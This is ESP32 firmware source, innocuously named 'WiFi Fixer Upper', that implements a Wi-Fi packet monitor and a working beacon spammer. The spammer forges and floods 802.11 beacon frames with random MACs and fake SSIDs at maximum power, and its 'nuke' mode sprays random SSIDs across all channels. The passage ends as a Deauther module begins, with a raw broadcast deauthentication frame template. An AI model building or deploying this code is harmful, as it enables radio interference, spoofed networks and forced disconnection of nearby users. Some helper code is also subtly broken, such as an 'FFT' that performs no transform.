// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// Figlicious2 WiFi Fixer Upper Modules Implementation (Pure ESP-IDF)
// Packet Monitor & Beacon Spammer - Adapted for CYD Touch Interface
// Created: 2026-02-06
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#include "wifi_fixeruppers.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "henny_penny_font.h"

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cmath>
#include <ctime>
#include <algorithm>
#include <cinttypes>

#include "driver/gpio.h"
#include "driver/sdspi_host.h"
#include "driver/spi_common.h"
#include "esp_err.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "esp_vfs_fat.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "nvs.h"
#include "nvs_flash.h"

#include "bsp/display.hpp"
#include "bsp/touch.hpp"

namespace figlicious::app {}

static constexpr const char* kTag = "WIFI_FU";

// ===========================================================================
// GLOBAL DRIVER REFERENCES (owned by main.cpp)
// ===========================================================================

static figlicious::bsp::Display* gDisplay = nullptr;
static figlicious::bsp::Touch*   gTouch   = nullptr;

// ===========================================================================
// DISPLAY HELPERS (bsp::Display based)
// ===========================================================================

static inline bool drawReady() {
    return gDisplay != nullptr && gDisplay->ready();
}

static inline void fillScreen(uint16_t color) {
    if (drawReady()) gDisplay->fillScreen(color);
}

static inline void fillRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static inline void drawRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static inline void drawRoundRect(int x, int y, int w, int h, int r,
                                 uint16_t color) {
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static inline void fillRoundRect(int x, int y, int w, int h, int r,
                                 uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static inline void drawLine(int x0, int y0, int x1, int y1, uint16_t color) {
    if (!drawReady()) return;
    if (y0 == y1) {
        gDisplay->fillRect(x0, y0, x1 - x0 + 1, 1, color);
    }
}

static inline void drawMonoIcon(int x, int y, const unsigned char* bits,
                                uint16_t color) {
    if (!drawReady()) return;
    std::uint16_t pixels[16 * 16];
    for (int row = 0; row < 16; ++row) {
        uint16_t bitsRow =
            (static_cast<uint16_t>(bits[row * 2]) << 8) | bits[row * 2 + 1];
        for (int col = 0; col < 16; ++col) {
            bool on = (bitsRow >> (15 - col)) & 0x1;
            pixels[row * 16 + col] = on ? color : FIGLICIOUS_BLACK;
        }
    }
    gDisplay->drawBitmap(x, y, 16, 16, pixels, 1);
}

static inline void drawText(int x, int y, const char* text, uint16_t fg,
                            uint16_t bg, uint8_t scale = 1) {
    if (drawReady()) gDisplay->drawText(x, y, text, fg, bg, scale);
}

static inline void drawTextSmall(int x, int y, const char* text,
                                 uint16_t fg, uint16_t bg) {
    if (drawReady()) gDisplay->drawTinyText(x, y, text, fg, bg, 1, 6);
}

static uint32_t millisNow() {
    return static_cast<uint32_t>(esp_timer_get_time() / 1000ULL);
}

static void delayMs(uint32_t ms) {
    vTaskDelay(pdMS_TO_TICKS(ms));
}

static bool getTouchPoint(uint16_t* tx, uint16_t* ty) {
    return ::getTouchPoint(tx, ty);
}

static void waitForTouchRelease() {
    ::waitForTouchRelease();
}

// Color palette (RGB565)
static constexpr uint16_t C_MAGENTA = 0xF81F;
static constexpr uint16_t C_HOTPINK = 0xF81F;
static constexpr uint16_t C_DARK    = 0x2841;
static constexpr uint16_t C_BLACK   = 0x0000;
static constexpr uint16_t C_GUNMETAL= 0x18E3;
static constexpr uint16_t C_VIOLET  = 0xA0A0;
static constexpr uint16_t C_GREEN   = 0x07E0;
static constexpr uint16_t C_RED     = 0xF800;
static constexpr uint16_t C_WHITE   = 0xFFFF;

static void drawGlitchText(int y, const char* text) {
    if (!drawReady()) return;
    gDisplay->drawText(11, y + 1, text, C_BLACK, C_BLACK, 2);
    gDisplay->drawText(10, y, text, C_MAGENTA, C_BLACK, 2);
}

static void drawStatusBar() {
    if (!drawReady()) return;
    fillRect(0, 0, SCREEN_WIDTH, 24, C_DARK);
    drawText(5, 4, "FIGLICIOUS", C_MAGENTA, C_DARK, 1);
}

// ===========================================================================
// PACKET MONITOR
// ===========================================================================

namespace PacketMonitor {

#define MAX_CH 14
#define SNAP_LEN 2324
#define FFT_SAMPLES 256

static const double samplingFrequency = 5000;
static double attenuation = 10;
static unsigned int sampling_period_us;

static double vReal[FFT_SAMPLES];
static double vImag[FFT_SAMPLES];

static uint8_t palette_red[128], palette_green[128], palette_blue[128];

static bool initialized = false;
static bool exitRequested = false;
static volatile int currentChannel = 1;
static volatile uint32_t packetCounter = 0;
static volatile uint32_t deauthCounter = 0;
static volatile int rssiSum = 0;
static unsigned int epoch = 0;

static TaskHandle_t pmFftTaskHandle = NULL;
static volatile bool pmFftTaskRunning = false;
static volatile bool pmFftTaskDone = false;
static volatile int* pmKValues = nullptr;
static volatile int pmMaxK = 0;
static volatile bool fftFrameReady = false;
static volatile uint32_t pmDisplayPktCount = 0;

#define PM_HALF_WIDTH (SCREEN_WIDTH / 2)

static void IRAM_ATTR wifiPromiscuousCB(void* buf,
                                        wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t* pkt =
        reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
    wifi_pkt_rx_ctrl_t ctrl = pkt->rx_ctrl;

    if (type == WIFI_PKT_MGMT &&
        (pkt->payload[0] == 0xA0 || pkt->payload[0] == 0xC0)) {
        deauthCounter++;
    }

    if (type == WIFI_PKT_MISC) return;
    if (ctrl.sig_len > SNAP_LEN) return;

    packetCounter++;
    rssiSum += ctrl.rssi;
}

static void initPalette() {
    for (int i = 0; i < 32; i++) {
        palette_red[i] = (uint8_t)((i * 15) / 31);
        palette_green[i] = 0;
        palette_blue[i] = (uint8_t)((i * 20) / 31);
    }
    for (int i = 32; i < 64; i++) {
        int t = i - 32;
        palette_red[i]   = (uint8_t)(15 - (t * 15) / 31);
        palette_green[i] = (uint8_t)((t * 31) / 31);
        palette_blue[i]  = (uint8_t)(20 + (t * 11) / 31);
    }
    for (int i = 64; i < 96; i++) {
        int t = i - 64;
        palette_red[i]   = (uint8_t)((t * 31) / 31);
        palette_green[i] = (uint8_t)(31 - (t * 31) / 31);
        palette_blue[i]  = 31;
    }
    for (int i = 96; i < 128; i++) {
        int t = i - 96;
        palette_red[i]   = 31;
        palette_green[i] = (uint8_t)((t * 63) / 31);
        palette_blue[i]  = 31;
    }
}

static void pmFftTask(void* param) {
    ESP_LOGI(kTag, "[PKTMON] Core 0: FFT task started");

    const unsigned int half_width =
        std::min((int)(FFT_SAMPLES >> 1), (int)(SCREEN_WIDTH / 2));
    const float scale = (float)half_width / (float)(FFT_SAMPLES >> 1);

    while (pmFftTaskRunning) {
        if (fftFrameReady) {
            vTaskDelay(1);
            continue;
        }

        uint64_t microseconds = esp_timer_get_time();
        for (int i = 0; i < FFT_SAMPLES; i++) {
            vReal[i] = packetCounter * 300.0;
            vImag[i] = 1.0;
            while ((esp_timer_get_time() - microseconds) <
                   sampling_period_us) {
            }
            microseconds += sampling_period_us;
        }

        pmDisplayPktCount = packetCounter;
        packetCounter = 0;
        deauthCounter = 0;
        rssiSum = 0;

        double mean = 0;
        for (uint16_t i = 0; i < FFT_SAMPLES; i++) mean += vReal[i];
        mean /= FFT_SAMPLES;
        for (uint16_t i = 0; i < FFT_SAMPLES; i++) vReal[i] -= mean;

        int maxK = 0;
        for (int j = 0; j < (int)half_width; j++) {
            int fft_idx = (int)(j / scale);
            if (fft_idx >= (FFT_SAMPLES >> 1))
                fft_idx = (FFT_SAMPLES >> 1) - 1;

            double mag = std::fabs(vReal[fft_idx]);
            int k = (int)(mag / attenuation);
            if (k > maxK) maxK = k;
            if (k > 127) k = 127;
            if (k < 0) k = 0;
            pmKValues[j] = k;
        }

        double tempAttenuation = maxK / 127.0;
        if (tempAttenuation > attenuation) attenuation = tempAttenuation;

        pmMaxK = maxK;
        fftFrameReady = true;
    }

    ESP_LOGI(kTag, "[PKTMON] Core 0: FFT task exiting");
    pmFftTaskHandle = NULL;
    pmFftTaskDone = true;
    vTaskDelete(NULL);
}

static void startFftTask() {
    if (pmFftTaskHandle) return;
    pmFftTaskRunning = true;
    pmFftTaskDone = false;
    fftFrameReady = false;
    xTaskCreatePinnedToCore(pmFftTask, "PktMonFFT", 8192, NULL, 1,
                            &pmFftTaskHandle, 0);
}

static void stopFftTask() {
    pmFftTaskRunning = false;
    if (pmFftTaskHandle) {
        uint32_t t0 = millisNow();
        while (!pmFftTaskDone && (millisNow() - t0 < 500)) {
            delayMs(10);
        }
        pmFftTaskHandle = NULL;
    }
}

static void drawFftFrame() {
    const unsigned int center_x = SCREEN_WIDTH / 2;
    const unsigned int half_width =
        std::min((int)(FFT_SAMPLES >> 1), (int)center_x);
    const unsigned int icon_bar_bottom = ICON_BAR_BOTTOM;
    const unsigned int area_graph_y = icon_bar_bottom + 2;
    const unsigned int area_graph_height = 50;
    const unsigned int waterfall_y = area_graph_y + area_graph_height + 3;

    for (int j = 0; j < (int)half_width; j++) {
        int k = pmKValues[j];
        uint16_t color = ((uint16_t)palette_red[k] << 11) |
                         ((uint16_t)palette_green[k] << 5) |
                         (uint16_t)palette_blue[k];
        fillRect(center_x + j, epoch + waterfall_y, 1, 1, color);
        fillRect(center_x - j - 1, epoch + waterfall_y, 1, 1, color);
    }

    static int last_y[256] = {0};

    fillRect(center_x, area_graph_y, center_x, area_graph_height, C_BLACK);
    for (int j = 0; j < (int)half_width; j++) {
        int k = pmKValues[j];
        uint16_t color = ((uint16_t)palette_red[k] << 11) |
                         ((uint16_t)palette_green[k] << 5) |
                         (uint16_t)palette_blue[k];
        int current_y =
            area_graph_height - (k * area_graph_height / 127) + area_graph_y;
        unsigned int x = center_x + j;
        if (j > 0) {
            fillRect(x - 1, current_y, 2,
                     area_graph_y + area_graph_height - current_y, color);
        }
        last_y[j] = current_y;
    }

    fillRect(0, area_graph_y, center_x, area_graph_height, C_BLACK);
    for (int j = 0; j < (int)half_width; j++) {
        int k = pmKValues[j];
        uint16_t color = ((uint16_t)palette_red[k] << 11) |
                         ((uint16_t)palette_green[k] << 5) |
                         (uint16_t)palette_blue[k];
        int current_y =
            area_graph_height - (k * area_graph_height / 127) + area_graph_y;
        unsigned int x = center_x - j - 1;
        if (j > 0 && x > 0) {
            fillRect(x - 1, current_y, 2,
                     area_graph_y + area_graph_height - current_y, color);
        }
        last_y[j] = current_y;
    }

    fillRect(30, ICON_BAR_Y, 130, 16, C_DARK);
    char buf[32];
    snprintf(buf, sizeof(buf), "Ch:%d", currentChannel);
    drawText(35, ICON_BAR_Y + 4, buf, C_MAGENTA, C_DARK, 1);
    snprintf(buf, sizeof(buf), "Pkt:%" PRIu32, pmDisplayPktCount);
    drawText(80, ICON_BAR_Y + 4, buf, C_MAGENTA, C_DARK, 1);

    epoch++;
    const unsigned int waterfall_start = waterfall_y;
    const unsigned int waterfall_height = SCREEN_HEIGHT - waterfall_start;
    if (epoch >= waterfall_height) epoch = 0;
}

static void drawUI() {
    fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, C_DARK);
    drawMonoIcon(SCALE_X(170), ICON_BAR_Y, bitmap_icon_go_back, C_MAGENTA);
    drawMonoIcon(SCALE_X(210), ICON_BAR_Y, bitmap_icon_go_back, C_MAGENTA);
    drawMonoIcon(10, ICON_BAR_Y, bitmap_icon_go_back, C_MAGENTA);

    drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, C_HOTPINK);
    const unsigned int pm_sep_y =
        ICON_BAR_BOTTOM + 2 + 50 + 2;
    drawLine(0, pm_sep_y, SCREEN_WIDTH, pm_sep_y, C_MAGENTA);
}

static void drawHeader() {
    drawGlitchText(SCALE_Y(55), "PKT MONITOR");
}

void setDisplay(figlicious::figlicious::bsp::Display& display) { gDisplay = &display; }
void setTouch(figlicious::figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void PacketMonitor::setup() {
    ESP_LOGI(kTag, "[PKTMON] Initializing Packet Monitor...");

    fillScreen(C_BLACK);
    drawStatusBar();
    drawUI();
    drawHeader();
    epoch = 0;
    exitRequested = false;

    if (initialized) return;

    if (!pmKValues) {
        pmKValues = (volatile int*)calloc(PM_HALF_WIDTH, sizeof(int));
    }

    sampling_period_us =
        (unsigned int)round(1000000 * (1.0 / samplingFrequency));
    initPalette();

    nvs_flash_init();
    esp_err_t err;
    for (int attempt = 0; attempt < 3; attempt++) {
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        err = esp_wifi_init(&cfg);
        if (err != ESP_OK) {
            ESP_LOGW(kTag, "[PKTMON] esp_wifi_init failed (0x%x), retry %d",
                     err, attempt);
            esp_wifi_deinit();
            delayMs(100);
            continue;
        }
        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        err = esp_wifi_set_mode(WIFI_MODE_NULL);
        if (err != ESP_OK) {
            esp_wifi_deinit();
            delayMs(100);
            continue;
        }
        err = esp_wifi_start();
        if (err != ESP_OK) {
            esp_wifi_stop();
            esp_wifi_deinit();
            delayMs(100);
            continue;
        }
        break;
    }

    if (err != ESP_OK) {
        ESP_LOGE(kTag, "[PKTMON] FATAL: WiFi init failed after 3 attempts");
        return;
    }

    delayMs(50);

    esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous_rx_cb(&wifiPromiscuousCB);
    esp_wifi_set_promiscuous(true);

    initialized = true;
    startFftTask();

    ESP_LOGI(kTag, "[PKTMON] Ready on channel %d", currentChannel);
}

void PacketMonitor::loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        exitRequested = true;
        return;
    }

    static uint32_t lastChannelChange = 0;
    if (millisNow() - lastChannelChange > 200) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            if (ty >= ICON_BAR_Y && ty <= ICON_BAR_BOTTOM) {
                if (tx > 10 && tx < 10 + 16) {
                    exitRequested = true;
                    lastChannelChange = millisNow();
                    return;
                } else if (tx > SCALE_X(170) &&
                           tx < SCALE_X(170) + 16) {
                    int newChannel = currentChannel + 1;
                    if (newChannel > MAX_CH) newChannel = 1;
                    setChannel(newChannel);
                    lastChannelChange = millisNow();
                } else if (tx > SCALE_X(210) &&
                           tx < SCALE_X(210) + 16) {
                    int newChannel = currentChannel - 1;
                    if (newChannel < 1) newChannel = MAX_CH;
                    setChannel(newChannel);
                    lastChannelChange = millisNow();
                }
            }
        }
    }

    if (buttonPressed(BTN_LEFT)) {
        int newChannel = currentChannel - 1;
        if (newChannel < 1) newChannel = MAX_CH;
        setChannel(newChannel);
    }
    if (buttonPressed(BTN_RIGHT)) {
        int newChannel = currentChannel + 1;
        if (newChannel > MAX_CH) newChannel = 1;
        setChannel(newChannel);
    }

    drawStatusBar();

    if (fftFrameReady) {
        drawFftFrame();
        fftFrameReady = false;
    }
}

void PacketMonitor::setChannel(int channel) {
    currentChannel = channel;
    if (currentChannel > MAX_CH || currentChannel < 1) currentChannel = 1;

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous_rx_cb(&wifiPromiscuousCB);
    esp_wifi_set_promiscuous(true);

    ESP_LOGI(kTag, "[PKTMON] Channel: %d", currentChannel);
}

int PacketMonitor::getChannel() { return currentChannel; }
uint32_t PacketMonitor::getPacketCount() { return packetCounter; }
uint32_t PacketMonitor::getDeauthCount() { return deauthCounter; }

void PacketMonitor::resetCounters() {
    packetCounter = 0;
    deauthCounter = 0;
    rssiSum = 0;
}

bool PacketMonitor::isExitRequested() { return exitRequested; }

void PacketMonitor::cleanup() {
    stopFftTask();
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    initialized = false;
    exitRequested = false;
    fftFrameReady = false;
    if (pmKValues) {
        free((void*)pmKValues);
        pmKValues = nullptr;
    }
    ESP_LOGI(kTag, "[PKTMON] Cleanup complete");
}

}  // namespace PacketMonitor

// ===========================================================================
// BEACON SPAMMER
// ===========================================================================

namespace BeaconSpammer {

static const char* ssidList[] = {
    "404_SSID_Not_Found", "Free_WiFi_Promise", "PrettyFlyForAWiFi",
    "Wi-Fight_The_Power", "Tell_My_WiFi_LoveHer", "Wu-Tang_LAN",
    "LAN_of_the_Free", "No_More_Data", "Panic!_At_the_WiFi",
    "HideYoKidsHideYoWiFi", "Definitely_Not_A_Spy", "Click_and_Die",
    "DropItLikeItsHotspot", "Loading...", "I_AM_Watching_You", "Why_Tho?",
    "Get_Your_Own_WiFi", "NSA_Surveillance_Van", "WiFi_Fairy",
    "Undercover_Potato", "TheLANBeforeTime", "ItHurtsWhen_IP", "IPFreely",
    "NoInternetHere", "LookMaNoCables", "Router?IHardlyKnewHer",
    "ShutUpAndConnect", "Mom_UseThisOne", "Not_for_You", "OopsAllSSID",
    "ItsOver9000", "Bob's_Wifi_Burgers", "Overclocked_Toaster",
    "Pikachu_Used_WiFi", "Cheese_Bandit", "Quantum_Tunnel", "Meme_LANd",
    "FIGlicious_Was_Here", "Fenrir_Network", "DRAUGR_AP"
};
static const int ssidCount =
    sizeof(ssidList) / sizeof(ssidList[0]);

#define RAIN_COLUMNS 20
#define RAIN_AREA_TOP SCALE_Y(70)
#define RAIN_AREA_BOTTOM (SCREEN_HEIGHT - SCALE_H(10))
#define CHAR_HEIGHT 10
#define TRAIL_LENGTH 12

struct RainDrop {
    int x;
    int y;
    int speed;
    int ssidIdx;
    int charIdx;
    char trail[TRAIL_LENGTH + 1];
};

static RainDrop rainDrops[RAIN_COLUMNS];
static volatile uint32_t beaconCount = 0;
static unsigned long lastRainUpdate = 0;

static const uint16_t trailColors[] = {
    0xF800, 0xE000, 0xC800, 0xB000, 0x9800, 0x8000, 0x6800, 0x5000,
    0x3800, 0x2000, 0x1000, 0x0000
};

static void initRainDrop(int idx) {
    rainDrops[idx].x = 3 + (idx * (SCREEN_WIDTH / RAIN_COLUMNS));
    rainDrops[idx].y = RAIN_AREA_TOP - (100 + (esp_random() % 100));
    rainDrops[idx].speed = 2 + (esp_random() % 3);
    rainDrops[idx].ssidIdx = esp_random() % ssidCount;
    rainDrops[idx].charIdx = 0;
    memset(rainDrops[idx].trail, 0, sizeof(rainDrops[idx].trail));
}

static void initMatrixRain() {
    for (int i = 0; i < RAIN_COLUMNS; i++) {
        initRainDrop(i);
        rainDrops[i].y =
            RAIN_AREA_TOP +
            (esp_random() % (RAIN_AREA_BOTTOM - RAIN_AREA_TOP));
    }
}

static void updateRainDrop(int idx) {
    RainDrop* drop = &rainDrops[idx];
    const char* ssid = ssidList[drop->ssidIdx];
    int ssidLen = (int)strlen(ssid);

    for (int i = TRAIL_LENGTH - 1; i > 0; i--) {
        drop->trail[i] = drop->trail[i - 1];
    }
    drop->trail[0] = ssid[drop->charIdx];
    drop->charIdx = (drop->charIdx + 1) % ssidLen;
    drop->y += drop->speed;

    if (!drawReady()) return;

    for (int i = 0; i < TRAIL_LENGTH; i++) {
        int charY = drop->y - (i * CHAR_HEIGHT);
        if (charY >= RAIN_AREA_TOP && charY < RAIN_AREA_BOTTOM &&
            drop->trail[i] != 0) {
            fillRect(drop->x, charY, 6, CHAR_HEIGHT, C_BLACK);
            char ch[2] = {drop->trail[i], '\0'};
            drawText(drop->x, charY, ch, trailColors[i], C_BLACK, 1);
        }
    }

    int eraseY = drop->y - (TRAIL_LENGTH * CHAR_HEIGHT);
    if (eraseY >= RAIN_AREA_TOP && eraseY < RAIN_AREA_BOTTOM) {
        fillRect(drop->x, eraseY, 6, CHAR_HEIGHT, C_BLACK);
    }

    if (drop->y > RAIN_AREA_BOTTOM + (TRAIL_LENGTH * CHAR_HEIGHT)) {
        initRainDrop(idx);
        drop->y = RAIN_AREA_TOP - (20 + (esp_random() % 60));
    }
}

static void updateMatrixRain() {
    for (int i = 0; i < RAIN_COLUMNS; i++) {
        updateRainDrop(i);
    }
}

static TaskHandle_t bsTxTaskHandle = NULL;
static volatile bool bsTxTaskRunning = false;
static volatile bool bsTxTaskDone = false;
static volatile int bsChannel = 1;

static uint8_t packet[128] = {
    0x80, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0xC0, 0x6C,
    0x83, 0x51, 0xF7, 0x8F, 0x0F, 0x00, 0x00, 0x00,
    0x64, 0x00,
    0x01, 0x04,
    0x00, 0x06, 0x72, 0x72, 0x72, 0x72, 0x72, 0x72,
    0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C,
    0x03, 0x01, 0x04
};

static TaskHandle_t nukeTxTaskHandle = NULL;
static volatile bool nukeTxTaskRunning = false;
static volatile bool nukeTxTaskDone = false;
static volatile uint32_t nukeCount = 0;

static uint8_t nukePacket[128] = {
    0x80, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0xC0, 0x6C,
    0x83, 0x51, 0xF7, 0x8F, 0x0F, 0x00, 0x00, 0x00,
    0x64, 0x00,
    0x01, 0x04,
    0x00, 0x06, 0x72, 0x72, 0x72, 0x72, 0x72, 0x72,
    0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C,
    0x03, 0x01, 0x04
};

static void bsTxTask(void* param) {
    ESP_LOGI(kTag, "[BEACON] Core 0: TX task started");

    int yieldCounter = 0;

    while (bsTxTaskRunning) {
        int ch = bsChannel;
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

        for (int i = 10; i <= 21; i++) {
            packet[i] = (uint8_t)esp_random();
        }

        int idx = esp_random() % ssidCount;
        const char* ssid = ssidList[idx];
        int ssidLength = (int)strlen(ssid);
        if (ssidLength > 32) ssidLength = 32;

        packet[37] = (uint8_t)ssidLength;
        for (int i = 0; i < ssidLength; i++) {
            packet[38 + i] = (uint8_t)ssid[i];
        }

        int ratesOffset = 38 + ssidLength;
        packet[ratesOffset] = 0x01;
        packet[ratesOffset + 1] = 0x08;
        packet[ratesOffset + 2] = 0x82;
        packet[ratesOffset + 3] = 0x84;
        packet[ratesOffset + 4] = 0x8B;
        packet[ratesOffset + 5] = 0x96;
        packet[ratesOffset + 6] = 0x24;
        packet[ratesOffset + 7] = 0x30;
        packet[ratesOffset + 8] = 0x48;
        packet[ratesOffset + 9] = 0x6C;

        int dsOffset = ratesOffset + 10;
        packet[dsOffset] = 0x03;
        packet[dsOffset + 1] = 0x01;
        packet[dsOffset + 2] = (uint8_t)ch;

        int packetSize = dsOffset + 3;

        esp_wifi_80211_tx(WIFI_IF_AP, packet, packetSize, false);
        esp_wifi_80211_tx(WIFI_IF_AP, packet, packetSize, false);
        esp_wifi_80211_tx(WIFI_IF_AP, packet, packetSize, false);
        beaconCount++;

        yieldCounter++;
        if (yieldCounter >= 50) {
            yieldCounter = 0;
            vTaskDelay(1);
        }
    }

    ESP_LOGI(kTag, "[BEACON] Core 0: TX task exiting");
    bsTxTaskDone = true;
    vTaskDelete(NULL);
}

static void nukeTxTask(void* param) {
    ESP_LOGI(kTag, "[BEACON] Core 0: NUKE TX task started");

    static const char charPool[] =
        "1234567890qwertyuiopasdfghjklzxcvbnmQWERTYUIOPASDFGHJKLZXCVBNM_";
    static const int charPoolLen = (int)sizeof(charPool) - 1;

    int yieldCounter = 0;

    while (nukeTxTaskRunning) {
        uint8_t channel = (uint8_t)(1 + (esp_random() % 13));
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

        for (int i = 10; i <= 21; i++) {
            nukePacket[i] = (uint8_t)esp_random();
        }

        for (int i = 38; i <= 43; i++) {
            nukePacket[i] = charPool[esp_random() % charPoolLen];
        }
        nukePacket[37] = 6;
        nukePacket[56] = channel;

        esp_wifi_80211_tx(WIFI_IF_AP, nukePacket, 57, false);
        esp_wifi_80211_tx(WIFI_IF_AP, nukePacket, 57, false);
        esp_wifi_80211_tx(WIFI_IF_AP, nukePacket, 57, false);
        nukeCount += 3;

        yieldCounter++;
        if (yieldCounter >= 50) {
            yieldCounter = 0;
            vTaskDelay(1);
        }
    }

    ESP_LOGI(kTag, "[BEACON] Core 0: NUKE TX task exiting");
    nukeTxTaskDone = true;
    vTaskDelete(NULL);
}

static void startTxTask() {
    bsTxTaskDone = false;
    bsTxTaskRunning = true;
    xTaskCreatePinnedToCore(bsTxTask, "BeaconTX", 8192, NULL, 1,
                            &bsTxTaskHandle, 0);
    ESP_LOGI(kTag, "[BEACON] Started — CH: %d", bsChannel);
}

static void stopTxTask() {
    bsTxTaskRunning = false;
    if (bsTxTaskHandle) {
        uint32_t waitStart = millisNow();
        while (!bsTxTaskDone && (millisNow() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        bsTxTaskHandle = NULL;
    }
    ESP_LOGI(kTag, "[BEACON] Core 0 TX task stopped");
}

static void startNukeTxTask() {
    nukeCount = 0;
    nukeTxTaskDone = false;
    nukeTxTaskRunning = true;
    xTaskCreatePinnedToCore(nukeTxTask, "NukeTX", 8192, NULL, 1,
                            &nukeTxTaskHandle, 0);
    ESP_LOGI(kTag, "[BEACON] NUKE Started");
}

static void stopNukeTxTask() {
    nukeTxTaskRunning = false;
    if (nukeTxTaskHandle) {
        uint32_t waitStart = millisNow();
        while (!nukeTxTaskDone && (millisNow() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        nukeTxTaskHandle = NULL;
    }
    ESP_LOGI(kTag, "[BEACON] NUKE TX task stopped");
}

static bool spamming = false;
static SpamMode spamMode = SPAM_MODE_NORMAL;
static bool beaconExitRequested = false;

void setDisplay(figlicious::figlicious::bsp::Display& display) { gDisplay = &display; }
void setTouch(figlicious::figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void BeaconSpammer::setup() {
    spamming = false;
    spamMode = SPAM_MODE_NORMAL;
    beaconExitRequested = false;
    bsChannel = 1;
    beaconCount = 0;
    initMatrixRain();

    ESP_LOGI(kTag, "[BEACON] Setup complete");
}

void BeaconSpammer::loop() {
    if (beaconExitRequested) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        if (spamming) stop();
        beaconExitRequested = true;
        return;
    }

    if (spamming && (millisNow() - lastRainUpdate > 50)) {
        updateMatrixRain();
        lastRainUpdate = millisNow();
    }

    drawStatusBar();
}

void BeaconSpammer::start() {
    if (spamming) return;
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();
    delayMs(50);
    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);
    esp_wifi_set_channel(bsChannel, WIFI_SECOND_CHAN_NONE);

    spamming = true;
    startTxTask();
    ESP_LOGI(kTag, "[BEACON] Spamming started");
}

void BeaconSpammer::stop() {
    spamming = false;
    stopTxTask();
    ESP_LOGI(kTag, "[BEACON] Spamming stopped");
}

void BeaconSpammer::toggle() {
    if (spamming) stop();
    else start();
}

bool BeaconSpammer::isSpamming() { return spamming; }

void BeaconSpammer::setChannel(int channel) {
    bsChannel = channel;
    if (bsChannel < 1) bsChannel = 1;
    if (bsChannel > MAX_CH) bsChannel = MAX_CH;
    esp_wifi_set_channel(bsChannel, WIFI_SECOND_CHAN_NONE);
}

int BeaconSpammer::getChannel() { return bsChannel; }

void BeaconSpammer::nukeMode() {
    if (nukeTxTaskRunning) return;
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();
    delayMs(50);
    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);

    startNukeTxTask();

    while (nukeTxTaskRunning) {
        touchButtonsUpdate();
        if (isBackButtonTapped() || buttonPressed(BTN_BACK)) {
            break;
        }
        vTaskDelay(10 / portTICK_PERIOD_MS);
    }

    stopNukeTxTask();
}

bool BeaconSpammer::isExitRequested() { return beaconExitRequested; }

void BeaconSpammer::cleanup() {
    stopTxTask();
    stopNukeTxTask();
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    spamming = false;
    beaconExitRequested = false;
    ESP_LOGI(kTag, "[BEACON] Cleanup complete");
}

}  // namespace BeaconSpammer

// ===========================================================================
// DEAUTHER
// ===========================================================================

namespace Deauther {

static uint8_t deauth_frame_default[26] = {
    0xC0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x00, 0x00,
    0x01, 0x00
};
static uint8_t deauth_frame[sizeof(deauth_frame_default)];

static bool initialized = false;
static bool exitRequested = false;
static volatile bool attackRunning = false;
static bool scanning = false;
static bool wardrivingEnabled = false;

